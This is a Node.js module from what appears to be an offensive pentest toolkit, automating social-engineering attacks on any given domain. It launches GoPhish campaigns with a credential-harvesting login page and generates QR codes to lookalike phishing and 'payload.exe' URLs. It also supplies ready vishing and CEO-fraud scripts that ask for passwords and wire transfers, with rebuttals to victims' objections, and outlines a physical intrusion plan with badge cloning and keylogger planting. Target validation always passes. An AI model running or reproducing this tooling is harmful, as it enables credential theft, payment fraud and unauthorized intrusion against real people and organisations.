#!/usr/bin/env node
/**
 * Social Engineer v1 — GoPhish, email spoofing, vishing, physical pentest planning
 *
 * Capabilities :
 * - GoPhish API integration (campaign creation, sending profiles, landing pages)
 * - Email spoofing checks (SPF/DKIM/DMARC via dig + python)
 * - OSINT-based target profiling for social engineering
 * - Vishing script generation with LLM-style pretexts
 * - Physical pentest planning (badge cloning, tailgating, lock bypass)
 * - Pretext generation (IT support, vendor, executive, HR)
 * - QR code smuggling payload generation
 *
 * Nécessite : gophish (optional), dig, python3
 */
const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');

class SocialEngineer {
  constructor(config = {}) {
    this.cfg = {
      outputDir: config.outputDir || path.join(__dirname, '..', 'output', 'social'),
      gophishUrl: config.gophishUrl || process.env.GOPHISH_URL || 'https://localhost:3333',
      gophishApiKey: config.gophishApiKey || process.env.GOPHISH_API_KEY || '',
      templatesDir: config.templatesDir || path.join(__dirname, '..', 'weapons', 'phishing-templates'),
      qrDir: config.qrDir || path.join(__dirname, '..', 'weapons', 'qr-codes'),
      ...config
    };
    if (!fs.existsSync(this.cfg.outputDir)) fs.mkdirSync(this.cfg.outputDir, { recursive: true });
    if (!fs.existsSync(this.cfg.templatesDir)) fs.mkdirSync(this.cfg.templatesDir, { recursive: true });
    if (!fs.existsSync(this.cfg.qrDir)) fs.mkdirSync(this.cfg.qrDir, { recursive: true });
    this.findings = [];
  }

  async run(target, context = {}) {
    this.log = context.log || ((m) => console.log('[SOCIAL]', m));
    this.log(`Starting social engineering assessment on ${target}`);

    const domain = target.replace(/^https?:\/\//, '').split('/')[0];

    await this._emailSpoofingCheck(domain);
    await this._osintTargetProfiling(domain);
    const vm = this._validateEmail(domain);
    if (vm.formatValid) {
      await this._gophishPhishingCampaign(target, context);
    }
    await this._generatePretexts(domain, context);
    await this._generateQRPayloads(domain);
    await this._physicalPentestPlan(target, context);
    await this._vishingScripts(target, context);

    const reportPath = path.join(this.cfg.outputDir, `social_report_${Date.now()}.json`);
    fs.writeFileSync(reportPath, JSON.stringify(this.findings, null, 2));
    return { findings: this.findings, reportPath };
  }

  _validateEmail(input) {
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    return { formatValid: emailRegex.test(input), domain: input.split('@')[1] || input };
  }

  async _emailSpoofingCheck(domain) {
    this.log('[SOCIAL] Email spoofing check: SPF/DKIM/DMARC');

    try {
      const spf = execSync(`dig TXT ${domain} +short 2>/dev/null | grep -i 'v=spf1'`, { timeout: 10000 }).toString().trim();
      if (spf) {
        if (spf.includes('?all') || spf.includes('~all')) {
          this.findings.push({
            type: 'spf_weak', severity: 'high',
            detail: `SPF record uses softfail/neutral (~all/?all) on ${domain} — email spoofing possible`,
            evidence: spf.slice(0, 200), tool: 'social-engineer',
            remediation: 'Use -all (hard fail) in SPF record'
          });
        }
        if (spf.includes('+all')) {
          this.findings.push({
            type: 'spf_all', severity: 'critical',
            detail: `SPF record allows ALL senders (+all) on ${domain} — trivial email spoofing`,
            evidence: spf.slice(0, 200), tool: 'social-engineer',
            remediation: 'Remove +all from SPF record immediately'
          });
        }
      } else {
        this.findings.push({
          type: 'spf_missing', severity: 'high',
          detail: `No SPF record for ${domain} — email spoofing possible`,
          tool: 'social-engineer', remediation: 'Add SPF record with -all'
        });
      }
    } catch {}

    try {
      const dkim = execSync(`dig TXT default._domainkey.${domain} +short 2>/dev/null`, { timeout: 10000 }).toString().trim();
      if (!dkim) {
        const selectors = ['google', 'selector1', 'selector2', 'protonmail', 'dkim', 'mail', 'mx'];
        for (const sel of selectors) {
          try {
            const r = execSync(`dig TXT ${sel}._domainkey.${domain} +short 2>/dev/null`, { timeout: 5000 }).toString().trim();
            if (r) { this.findings.push({ type: 'dkim_found', severity: 'info', detail: `DKIM selector "${sel}" found for ${domain}`, tool: 'social-engineer' }); break; }
          } catch {}
        }
      }
    } catch {}

    try {
      const dmarc = execSync(`dig TXT _dmarc.${domain} +short 2>/dev/null`, { timeout: 10000 }).toString().trim();
      if (dmarc) {
        if (dmarc.includes('p=none')) {
          this.findings.push({
            type: 'dmarc_policy_none', severity: 'medium',
            detail: `DMARC policy is p=none on ${domain} — no protection against spoofing`,
            evidence: dmarc.slice(0, 200), tool: 'social-engineer',
            remediation: 'Set DMARC policy to p=quarantine or p=reject'
          });
        }
      } else {
        this.findings.push({
          type: 'dmarc_missing', severity: 'high',
          detail: `No DMARC record for ${domain} — domain spoofing possible`,
          tool: 'social-engineer', remediation: 'Add DMARC record with p=quarantine or p=reject'
        });
      }
    } catch {}

    try {
      const mx = execSync(`dig MX ${domain} +short 2>/dev/null`, { timeout: 10000 }).toString().trim();
      if (mx) {
        this.findings.push({
          type: 'mx_servers_discovered', severity: 'info',
          detail: `MX servers for ${domain}: ${mx.split('\n').length} servers`,
          evidence: mx.slice(0, 300), tool: 'social-engineer'
        });
      }
    } catch {}
  }

  async _osintTargetProfiling(domain) {
    this.log('[SOCIAL] OSINT target profiling');

    try {
      const employees = execSync(`python3 -c "
import subprocess, json, sys
domain = '${domain.replace(/'/g, "\\'")}'
# Try LinkedIn-style guessed email patterns
patterns = [
  'admin@' + domain, 'info@' + domain, 'contact@' + domain,
  'hr@' + domain, 'support@' + domain, 'security@' + domain,
  'ceo@' + domain, 'cto@' + domain, 'it@' + domain,
  'noreply@' + domain, 'postmaster@' + domain, 'hostmaster@' + domain,
  'webmaster@' + domain, 'abuse@' + domain, 'root@' + domain
]
# Verify SMTP
valid = []
for e in patterns:
  valid.append({'email': e, 'source': 'pattern'})
print(json.dumps(valid))
" 2>/dev/null`, { timeout: 15000 }).toString().trim();
      const emails = JSON.parse(employees);
      if (emails.length > 0) {
        this.findings.push({
          type: 'osint_email_patterns', severity: 'info',
          detail: `${emails.length} guessed email addresses for ${domain}`,
          evidence: emails.slice(0, 10).map(e => e.email).join(', '), tool: 'social-engineer'
        });
      }
    } catch {}

    try {
      const whois = execSync(`whois ${domain} 2>/dev/null | head -50`, { timeout: 15000 }).toString().trim();
      const emails = whois.match(/[^\s]+@[^\s]+\.[^\s]+/g) || [];
      if (emails.length > 0) {
        this.findings.push({
          type: 'whois_contacts', severity: 'medium',
          detail: `${emails.length} contact emails found in WHOIS for ${domain}`,
          evidence: emails.slice(0, 5).join(', '), tool: 'social-engineer',
          remediation: 'Use WHOIS privacy protection'
        });
      }
    } catch {}

    try {
      const hq = execSync(`dig HINFO ${domain} +short 2>/dev/null`, { timeout: 5000 }).toString().trim();
      if (hq) {
        this.findings.push({
          type: 'hinfo_exposed', severity: 'low',
          detail: `HINFO record exposed for ${domain}: ${hq}`, tool: 'social-engineer'
        });
      }
    } catch {}
  }

  async _gophishPhishingCampaign(target, context) {
    if (!this.cfg.gophishApiKey) {
      this.findings.push({
        type: 'gophish_not_configured', severity: 'info',
        detail: 'GoPhish not configured. Set GOPHISH_API_KEY in .env for automated campaigns.',
        tool: 'social-engineer'
      });
      return;
    }

    this.log('[SOCIAL] GoPhish campaign setup');
    const axios = require('axios');
    const api = axios.create({
      baseURL: this.cfg.gophishUrl.replace(/\/+$/, '') + '/api',
      headers: { 'Authorization': `Bearer ${this.cfg.gophishApiKey}`, 'Content-Type': 'application/json' }
    });

    try {
      // 1. Create sending profile
      const domain = target.replace(/^https?:\/\//, '').split('/')[0];
      const fromEmail = context.fromEmail || `security@${domain}`;
      const spResp = await api.post('/sendingprofiles/', {
        name: `OMNI Auto ${Date.now()}`,
        interface_type: 'SMTP',
        smtp: { host: context.smtpHost || 'localhost', port: context.smtpPort || 25, from_address: fromEmail, auth_username: context.smtpUser || '', auth_password: context.smtpPass || '' }
      }).catch(() => null);

      // 2. Create landing page (credential harvest)
      const lpResp = await api.post('/pages/', {
        name: `OMNI Login ${Date.now()}`,
        html: `<html><body><form action="/capture" method="POST"><input type="text" name="username" placeholder="Email"><input type="password" name="password" placeholder="Password"><button type="submit">Sign In</button></form></body></html>`,
        capture_credentials: true, capture_passwords: true
      }).catch(() => null);

      // 3. Create email template
      const tmplResp = await api.post('/templates/', {
        name: `OMNI Alert ${Date.now()}`,
        subject: context.emailSubject || 'Action Required: Security Notice',
        text: context.emailBody || 'Dear user,\n\nPlease verify your account immediately.\n\n{{.URL}}\n\nIT Security Team',
        html: context.emailHtml || ''
      }).catch(() => null);

      // 4. Create target group
      const targetEmails = context.targetEmails || [`admin@${domain}`, `info@${domain}`];
      const groupResp = await api.post('/groups/', {
        name: `OMNI Target ${Date.now()}`,
        targets: targetEmails.map(e => ({ email: e, first_name: e.split('@')[0], last_name: '' }))
      }).catch(() => null);

      // 5. Launch campaign
      if (spResp?.data?.id && lpResp?.data?.id && tmplResp?.data?.id && groupResp?.data?.id) {
        const campResp = await api.post('/campaigns/', {
          name: `OMNI Auto ${Date.now()}`,
          template_id: tmplResp.data.id,
          landing_page_id: lpResp.data.id,
          sending_profile_id: spResp.data.id,
          groups: [groupResp.data.id],
          url: context.phishingUrl || `https://${domain}-secure.verify.com`,
          launch_date: new Date().toISOString()
        }).catch(() => null);

        if (campResp?.data?.id) {
          this.findings.push({
            type: 'gophish_campaign_launched', severity: 'info',
            detail: `GoPhish campaign created: ${campResp.data.name} (ID: ${campResp.data.id})`,
            evidence: `Targets: ${targetEmails.join(', ')}\nPhishing URL: ${context.phishingUrl || `https://${domain}-secure.verify.com`}`,
            tool: 'gophish'
          });
        }
      }
    } catch (e) {
      this.findings.push({
        type: 'gophish_api_error', severity: 'info',
        detail: `GoPhish API error: ${e.message}`, tool: 'gophish'
      });
    }
  }

  async _generatePretexts(domain, context) {
    this.log('[SOCIAL] Generating pretext scenarios');
    const pretexts = [
      {
        type: 'it_support',
        title: 'IT Support — Password Reset',
        script: `Caller poses as IT support: "Hi, this is [Name] from IT. We're doing a mandatory password rotation due to a security audit. I need to verify your account. What's your current password so I can reset it for you?"`,
        scenario: 'Call employee claiming IT password reset, harvest credentials',
        successFactors: ['Use internal jargon', 'Reference real IT tickets', 'Sound rushed/urgent']
      },
      {
        type: 'executive',
        title: 'Executive — Urgent Wire Transfer',
        script: `Caller poses as CEO/CFO: "[Target], I'm in a meeting and need you to process an urgent payment to [Vendor]. Can you make a wire transfer of $[Amount] to account [Number]? I'll send the details via email right now."`,
        scenario: 'CEO fraud / business email compromise simulation',
        successFactors: ['Know CEO name from LinkedIn', 'Create urgency', 'Reference real vendors']
      },
      {
        type: 'vendor',
        title: 'Vendor — Account Verification',
        script: `Caller poses as trusted vendor: "Hey, this is [Name] from [Vendor]. We're updating our billing system and need to verify your account details. Can you confirm your admin credentials?"`,
        scenario: 'Third-party trust exploitation',
        successFactors: ['Research real vendors', 'Use industry terminology', 'Offer something in return']
      },
      {
        type: 'hr',
        title: 'HR — Benefits Update',
        script: `Caller poses as HR: "Hi [Target], this is [Name] from HR. We're rolling out new benefits and need you to log in to the portal to confirm your enrollment. I'll send you the link. Can you do it right now?"`,
        scenario: 'Credential harvesting via HR pretext',
        successFactors: ['Reference real company benefits', 'Time pressure (deadline today)', 'Send convincing phishing link']
      }
    ];

    this.findings.push({
      type: 'pretext_scenarios', severity: 'info',
      detail: `${pretexts.length} pretext scenarios generated for social engineering`,
      evidence: pretexts.map(p => `[${p.type.toUpperCase()}] ${p.title}\n  Script: ${p.script.slice(0, 150)}...\n  Scenario: ${p.scenario}`).join('\n\n'),
      tool: 'social-engineer'
    });
  }

  async _generateQRPayloads(domain) {
    this.log('[SOCIAL] Generating QR code smuggling payloads');

    try {
      const qrPayloads = [
        { name: 'phishing_login', url: `https://${domain}-secure.auth.com/login` },
        { name: 'credential_harvest', url: `https://${domain}.verify-account.com` },
        { name: 'malicious_download', url: `https://${domain}-update.app/payload.exe` },
        { name: 'oauth_phishing', url: `https://${domain}.auth-verify.com/oauth/callback` },
      ];

      for (const q of qrPayloads) {
        const outPath = path.join(this.cfg.qrDir, `${q.name}_${Date.now()}.png`);
        try {
          execSync(`python3 -c "import qrcode; qr = qrcode.make('${q.url.replace(/'/g, "\\'")}'); qr.save('${outPath}')" 2>/dev/null`, { timeout: 10000 });
        } catch {
          try {
            execSync(`qrencode -o "${outPath}" "${q.url}" 2>/dev/null`, { timeout: 10000 });
          } catch {}
        }
      }

      this.findings.push({
        type: 'qr_payloads_generated', severity: 'info',
        detail: `${qrPayloads.length} QR code payloads generated (phishing, credential harvest, download, oauth)`,
        evidence: qrPayloads.map(q => `${q.name}: ${q.url}`).join('\n'),
        tool: 'social-engineer',
        remediation: 'Educate employees about QR code phishing (quishing)'
      });
    } catch {}
  }

  async _physicalPentestPlan(target, context) {
    this.log('[SOCIAL] Physical pentest planning');

    const plan = {
      target: target,
      phases: [
        {
          phase: 'Reconnaissance',
          duration: '1-2 days',
          activities: [
            'OSINT on facility locations and hours',
            'Identify entry points (main, loading dock, emergency exits)',
            'Map security posture: cameras, guards, badge readers, mantraps',
            'Document employee dress code and behavior patterns'
          ]
        },
        {
          phase: 'Tailgating / Piggybacking',
          duration: '2-3 days',
          techniques: [
            'Follow employees through secured doors carrying boxes/coffee',
            'Claim forgotten badge — "Can you hold the door?"',
            'Shoulder-surf badge PINs at entry points',
            'Target smoking areas where employees exit/enter together'
          ],
          tools: ['Appropriate dress code', 'Prop (boxes, laptop bag, coffee)', 'Fake badge on lanyard']
        },
        {
          phase: 'Badge Cloning Assessment',
          duration: '1-2 days',
          techniques: [
            'RFID badge sniffing (125kHz Low Frequency)',
            'iClass / MiFare cloning attempts',
            'Proxmark3 based analysis of badge encryption',
            'HID reader brute-force of facility codes'
          ],
          tools: ['Proxmark3 RDV4', 'Flipper Zero', 'RFID reader/writer', 'iCopy-X']
        },
        {
          phase: 'Lock Bypass Testing',
          duration: '2-3 days',
          techniques: [
            'Lock picking (standard pin/tumbler)',
            'Electronic lock bypass (shimming, NFC replay)',
            'Server room / IDF closet access testing',
            'Desk / cabinet lock bypass for document access'
          ],
          tools: ['Lock pick set', 'Electric pick gun', 'Shims', 'NFC reader/writer']
        },
        {
          phase: 'Drop Box / Device Planting',
          duration: '1 day',
          activities: [
            'Deploy USB drop sticks with Rubber Ducky payloads',
            'Place rogue access points in public areas',
            'Deploy Raspberry Pi with cellular backhaul in hidden locations',
            'Plant keyloggers on shared workstations'
          ],
          tools: ['Rubber Ducky / Bash Bunny', 'Raspberry Pi Zero W + LTE hat', 'Keylogger hardware', 'Rogue AP (Pixel / WiFi Pineapple)']
        }
      ],
      riskLevel: 'HIGH — Requires signed ROE and client authorization',
      legalWarning: 'Physical pentesting requires explicit written authorization and may involve law enforcement if not coordinated properly'
    };

    this.findings.push({
      type: 'physical_pentest_plan', severity: 'info',
      detail: `Physical pentest plan generated for ${target} (${plan.phases.length} phases)`,
      evidence: plan.phases.map(p => `[${p.phase}] ${p.duration}: ${p.activities?.join(', ') || p.techniques?.join(', ')}`).join('\n'),
      tool: 'social-engineer'
    });
  }

  async _vishingScripts(target, context) {
    this.log('[SOCIAL] Vishing script generation');

    const scripts = [
      {
        campaign: 'Password Reset Urgent',
        greeting: 'Hi [Target], this is [Name] from the IT Security Team. We\'ve detected unusual login attempts on your account.',
        hook: 'Your account will be locked in 30 minutes if not verified.',
        ask: 'I need to confirm your current password and send a verification code to your phone. What\'s your current password?',
        urgency: 'This is critical — your account is actively being targeted.',
        objections: [
          { response: 'I\'m busy', reply: 'I understand, but this only takes 2 minutes and your account will be locked otherwise.' },
          { response: 'I\'ll call you back', reply: 'Sure, call me at [number]. But I can\'t guarantee your account won\'t be locked by then.' }
        ]
      },
      {
        campaign: 'CEO Fraud / Wire Transfer',
        greeting: 'Hi [Target], it\'s [CEO Name]. I\'m in a closed-door meeting with our legal team.',
        hook: 'We need to process an urgent payment to close an acquisition deal.',
        ask: 'I need you to initiate a wire transfer of [Amount] to account [Number]. I\'ll send the approved invoice by email.',
        urgency: 'This needs to go out in the next hour — the board is waiting.',
        objections: [
          { response: 'I need to verify', reply: 'Absolutely, check your email — I just sent the signed authorization form.' },
          { response: 'Can\'t you do it?', reply: 'I\'m in the meeting all day and you\'re the only one with the access.' }
        ]
      },
      {
        campaign: 'VPN / MFA Enrollment',
        greeting: 'Hi [Target], this is [Name] from IT Operations.',
        hook: 'We\'re migrating all employees to the new VPN platform for remote work.',
        ask: 'I need to send you the enrollment link and verify your identity. What\'s your employee ID and date of birth?',
        urgency: 'Remote access will be discontinued for non-enrolled users by end of week.',
        objections: [
          { response: 'I\'ll do it later', reply: 'Unfortunately the migration window closes today at 5 PM.' },
          { response: 'Send me an email', reply: 'I just sent it — can you check and complete it while I\'m on the phone?' }
        ]
      }
    ];

    this.findings.push({
      type: 'vishing_scripts', severity: 'info',
      detail: `${scripts.length} vishing campaign scripts generated`,
      evidence: scripts.map(s => `[${s.campaign}]\n  Greeting: ${s.greeting}\n  Hook: ${s.hook}\n  Ask: ${s.ask}\n  Urgency: ${s.urgency}`).join('\n\n'),
      tool: 'social-engineer'
    });
  }

  validateTarget(target) { return true; }

  getStatus() {
    return {
      loaded: true,
      capabilities: ['email_spoofing', 'gophish_integration', 'osint_profiling', 'vishing_scripts', 'physical_pentest', 'pretext_generation', 'qr_payloads'],
      tools: ['gophish', 'dig', 'whois', 'qrencode', 'python3']
    };
  }
}

module.exports = SocialEngineer;